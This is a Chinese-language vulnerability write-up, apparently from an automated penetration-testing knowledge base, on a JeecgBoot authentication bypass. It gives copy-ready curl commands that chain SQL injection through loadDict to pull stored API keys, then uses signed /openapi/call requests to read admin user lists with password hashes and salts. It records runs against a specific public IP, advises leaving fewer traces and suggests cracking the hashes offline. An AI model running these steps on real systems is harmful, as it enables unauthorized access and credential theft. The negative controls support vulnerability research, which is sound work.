# JeecgBoot /openapi/call/{path} 以管理员身份读内部管理接口（垂直访问控制验证 / 认证绕过）

## 一句话
`/jeecgboot/openapi/call/{path}` 在 Shiro anon 名单内，鉴权只有 `appkey + timestamp + signature=md5(ak+sk+ts)`；
而 ak/sk、授权关系、目标 URL 全在库表里。用 `/sys/dict/loadDict` 任意 SQL 读取拿一组
`open_api_auth` 存量 AK/SK + `open_api_permission` 绑定后，服务端会按 `open_api.origin_url`
**以管理员身份**向内部 JeecgBoot 发起 GET，并把响应体原样返回 →
零登录读到 `sys_user` 全量口令哈希/盐，以及 admin 本人的 `getUserInfo`。

## 与已有条目的关系（不是重复，互补）
- `kb:jeecg-openapi-call-closed-oracle`（negative）：**零凭据**打 `/openapi/call/**` 恒回 Spring 默认 500，
  根因 `ApiAuthFilter.doFilter` 先 `findOpenApi()`，行不存在时 NPE fail-closed。
  该结论仅在「拿不到 AK/SK 或 open_api 行不存在」时成立。
- `kb:jeecgboot-pro-3.9.3-openapi-call-signed-proxy-内网回显-server-side request validation`（finding_id=90）：同一原语，
  证明的是「真实出站 + 内网响应体回显」，其"延伸"一栏把 admin 业务接口读取列为**未验证方向**。
- 本条（finding_id=96，追加 finding_id=905）：把该未验证方向落地 —— 同一原语命中 `open_api` 里指向
  `/jeecg-boot/sys/user/list`、`/jeecg-boot/sys/user/getUserInfo` 的记录，
  产出的是**管理员级数据读取（口令哈希/盐 + admin 身份）**，定级 Critical，
  与 server-side request validation 条目的定级/结论不同，单列。

## 前置条件
1. JeecgBoot 3.x / Pro 3.9.x；网关前缀 `/jeecgboot`
   （匿名 `GET /_app.config.js` 取 `VITE_GLOB_API_URL`，猜 `/jeecg-boot` 会落到 SPA 兜底）。
2. `/sys/dict/loadDict/{dictCode}` 任意 SQL 读取可用：
   dictCode = `表,展示列,值列,<原样拼进 WHERE 的条件>`，末尾带 `.pdf`/`.js` 绕 Shiro 静态后缀，
   `X-Sign` 盐在前端匿名 JS 里可离线复算。
3. 库中三表连成有效授权：
   - `open_api_auth`：`ak` / `sk` / `id`
   - `open_api_permission`：`api_auth_id`(=auth id) → `api_id`(= call 的 path)
   - `open_api`：`request_url`(= path)、`origin_url`(= 服务端实际去请求的内部 URL)
4. `open_api` 中存在指向内部管理接口的行，例如：
   - `http://<INTERNAL_HOST>:8080/jeecg-boot/sys/user/list?pageNo=1&pageSize=50`
   - `http://127.0.0.1:8080/jeecg-boot/sys/user/getUserInfo`
5. 零账号、零 Cookie、零登录态。

## 步骤

### 0) 取 AK/SK（loadDict）
```bash
H='https://<HOST>'; P='/jeecgboot'
# dictCode 四段：表,展示列,值列,条件；.pdf 同时充当合法 anon 静态后缀
DC='open_api_auth,ak,sk,1=1 ORDER BY @x.pdf'
CODE=$(python3 -c 'import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=","))' "$DC")
curl -sk --noproxy '*' "$H$P/sys/dict/loadDict/$CODE" \
  -H "X-Sign: <MD5(JSON({'x-path-variable':'<空>'}) + 前端盐).upper()>" \
  -H "X-TIMESTAMP: $(date +%s%3N)" -H 'X-Version: v3'
# → {"code":0,"result":[{"text":"<AK>","value":"<SK>"}, ...]}   text=ak, value=sk，多组逐个试
```
签名输入细节见 `kb:jeecgboot-pro-3.9.3-loaddict-dictcode-任意sql读取-xsign-静态后缀`。
（GET 无 query/body 时参与签名的是 `{"x-path-variable":"<dictCode 明文>"}`；回
`Sign签名校验失败` 时改对 `%20` 编码后的原文再算。）

### 1) 找指向内部 /sys/user/** 的行
```bash
DC='open_api,request_url,origin_url,1=1 ORDER BY @x.pdf'
# 在 result 里筛 origin_url 含 /sys/user/list 或 /sys/user/getUserInfo，
# 取对应 request_url 作为下一步 call 的 {path}（形如 zzXXXXXXXX）。

# 确认该 AK 被授权到该 api：
DC="open_api_permission,api_id,api_auth_id,api_auth_id='<AUTH_ID>' ORDER BY @x.pdf"
```

### 2) 签名代调（核心一发）
```bash
AK='<AK>'; SK='<SK>'; API_ID='<request_url>'
TS=$(date +%s%3N)
SIG=$(printf '%s' "$AK$SK$TS" | md5sum | cut -d' ' -f1)      # 小写；报签名错再试大写
curl -sk --noproxy '*' "$H$P/openapi/call/$API_ID" \
  -H "appkey: $AK" -H "timestamp: $TS" -H "signature: $SIG"
```
时间戳必须 13 位毫秒、与服务器时差 <5 分钟。

### 3) 两条读面
```text
A. sys/user/list      → {"code":0,"result":{"total":N,"records":[
                          {"username":"admin","password":"<HASH>","salt":"<SALT>",...}, ...]}}
   ⇒ 全量用户口令哈希 + 盐外泄；salt 已知可离线做口令强度验证，成功即后台可登录。

B. sys/user/getUserInfo → {"code":200,"result":{
                          "userInfo":{"username":"admin","realname":"...","userIdentity":2,...},
                          "sysAllDictItems":{...}}}
   ⇒ 返回的是 admin 本人 → 证明服务端以管理员身份转发（垂直访问控制验证成立）。
   ⇒ 注意：该响应内不含可复用的 session token，故结论是"管理员级读取"，
      不要据此宣称已完整接管后台。
```

## 判据
1. `/openapi/call/<path>` 回 **HTTP 200 且 code=0**，`result` 里是内部接口的业务 JSON（非错误信封）。
2. `records[].username=admin` 且同时有 `password`(16 位 hex，PBEWithMD5AndDES 密文) + `salt`(8 位)。
3. `userInfo.username=admin`、`userIdentity=2`。
4. 同一 AK 打 `open_api/add` 等写面仍 401 —— 说明不是把整个网关打开了，而是"读面按库中记录代调"。

## 阴性对照（必做）
```bash
# ① 写面仍需鉴权
curl -sk --noproxy '*' -X POST "$H$P/openapi/add" -H 'Content-Type: application/json' -d '{}'
#   → 401/93B {"success":false,"message":"token为空!","code":401}

# ② 错 sk / 该 AK 未被授予该 api
#   → Spring 默认 500，body 长度严格 = 116 + len(path)（Filter 层 fail-closed，无业务 message）

# ③ 无 signature 头 → 通用 500，无业务 message

# ④ query 不能覆盖 origin_url：call/<path>?a=b 与不带参字节数一致
# ⑤ 路径拼接不能换 api：call/<path>/..%2f<另一path> 被归一化为后者，且因该 AK 未授权 → 500/126B
```

## 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 默认 500，长度 = 116 + len(path) | `request_url` 在 `open_api` 表不存在 → Filter 层 NPE fail-closed |
| `appkey为空 / signature为空 / 时间戳为空/不合法 / 签名已过期(超过五分钟)` | 头缺失、时间戳不是毫秒或时差 >5min |
| `appkey错误 / signature签名错误 / 不存在认证信息 / 该appKey非预期当前接口` | AK/SK 不对，或 `open_api_permission` 没绑定该 api |
| `code:0` 但 result 为空 / `操作失败，null` | 出站成功但内部接口返回空，或内部服务不可达/需参 |
| 200 但是 HTML 页面 | 本机系统代理 mitm 了 → `curl --noproxy '*'`、`requests trust_env=False` |
| loadDict 回 401/93B「token为空!」 | 路径末尾没带 `.pdf/.js`，或 API 前缀猜错 |

## 影响与定级
- **Critical**：管理员后台接口的垂直访问控制验证/认证绕过，非预期获取管理员级数据
  （用户口令哈希+盐、admin 身份、字典全量），可作为后台接管的可信跳板。
- 边界：本轮未取得可复用 token，严格表述为"管理员级读取并具备登录后台的凭据前提"，
  不要直接写成"已完整接管后台"。
- 取数纪律：只取必要样本、串行 ≥2.6s、不批量导出用户数据。

## 取证记录（2026-11-18 UTC，执行机 i3088）
- 零 Cookie / 零登录态，python3 http.client 直连，串行 ≥2.6s。
- `GET /jeecgboot/openapi/call/<path1>`（appkey + md5(ak+sk+ts)）→ 200 / 1779B：
  `{"code":0,"result":{"total":2,"records":[{"username":"admin","password":"<HASH>","salt":"<SALT>",...}]}}`
- `GET /jeecgboot/openapi/call/<path2>` → 200 / 27525B：
  `{"code":200,"result":{"userInfo":{"username":"admin","realname":"...","userIdentity":2,...}}}`
- AK/SK 来源：`loadDict/open_api_auth,ak,sk,1=1 ORDER BY @x.pdf` → 61 组明文。

---

## 追加验证与边界补充（task#40 / finding_id=905，2026-11-19 UTC ~19:26，目标 http://121.43.52.210，JeecgBoot Pro 3.9.3）

同一实例、同一 `{path}=zzartx649r22` 的第二次独立复现（执行机 /opt/artex/data/tasks/40/i22590，
python3 requests，零 Cookie，串行 ≥2.7s），补充可直接照抄的细节：

### a) 完整三表链路（更省事的顺序）
1. `GET /jeecgboot/sys/dict/loadDict/open_api_auth,ak,sk,1=1 ORDER BY @x.pdf?pageSize=1000`
   → 200 / 7.2KB，**39 组**非空明文 AK/SK（text=ak，value=sk）。
2. `GET /jeecgboot/sys/dict/loadDict/open_api,request_url,origin_url,1=1 ORDER BY @x.pdf?pageSize=1000`
   → 200 / 105KB，命中 `{"text":"zzartx649r22","value":"http://<INTERNAL>:8080/jeecg-boot/sys/user/list?pageNo=1&pageSize=50"}`。
3. `GET /jeecgboot/sys/dict/loadDict/open_api_permission,api_id,api_auth_id,1=1 ORDER BY @x.pdf`
   → 200，`{"text":"zzartx649r22","value":"2123089150420811778"}`；
   回 `open_api_auth` 补读 `id` 列即得该 auth id 对应的 ak/sk。
   ⇒ 推荐顺序：先拿 path，再从 permission 反查 auth_id，最后只取那一组 AK/SK，少读一次表、少留痕迹。

### b) 该 path 的数据面（origin_url 指向 /sys/user/list 时）
`GET /jeecgboot/openapi/call/zzartx649r22`，头 `appkey / timestamp(13 位 ms) / signature=md5(ak+sk+ts)` 小写
→ HTTP 200 / 2591B：
```json
{"code":0,"message":"","result":{"current":1,"pages":1,"records":[
  {"username":"admin","realname":"管理员","password":"<HASH>","salt":"<SALT>","userIdentity":2,...},
  {"username":"qa***","password":"<HASH>","salt":"<SALT>"},
  {"username":"qa***","password":"<HASH>"}]}}
```
即代调等价于「管理员视角的分页用户列表」，一次拿到全量账号字段（含口令密文与盐）。

### c) 追加阴性对照（防止误判与过度宣称）
| 请求 | 回显 | 说明 |
|---|---|---|
| `POST /jeecgboot/openapi/add` body `{}` | 401 / 93B「token为空!」 | 写面仍需登录，整站未放开 |
| `call/zzartx649r22` 换错 SK | 500 / 128B | Filter fail-closed，长度=116+len(path) |
| `call/zzartx649r22` 去掉 signature | 500 / 128B | 同上 |
| `call/zzartx649r22?a=b` | 200 / 2591B，与无参一致 | **query 不能覆盖 origin_url**，目标 URL 完全由 DB 行决定 |
| `call/zzartx649r22/..%2fzz18507a07` | 500 / 126B | 路径被归一化为 zz18507a07，而该 AK 未获该 api 授权 → 不能借路径穿越换目标 |

### d) 结论表述
零登录、未取得可复用 token ⇒ 写「管理员级读取（口令哈希/盐 + 全量用户字段）与认证绕过」，
不要写成「已完整接管管理后台」；若要升级为后台登录，需用拿到的 salt+hash 离线还原口令后再走登录面验证。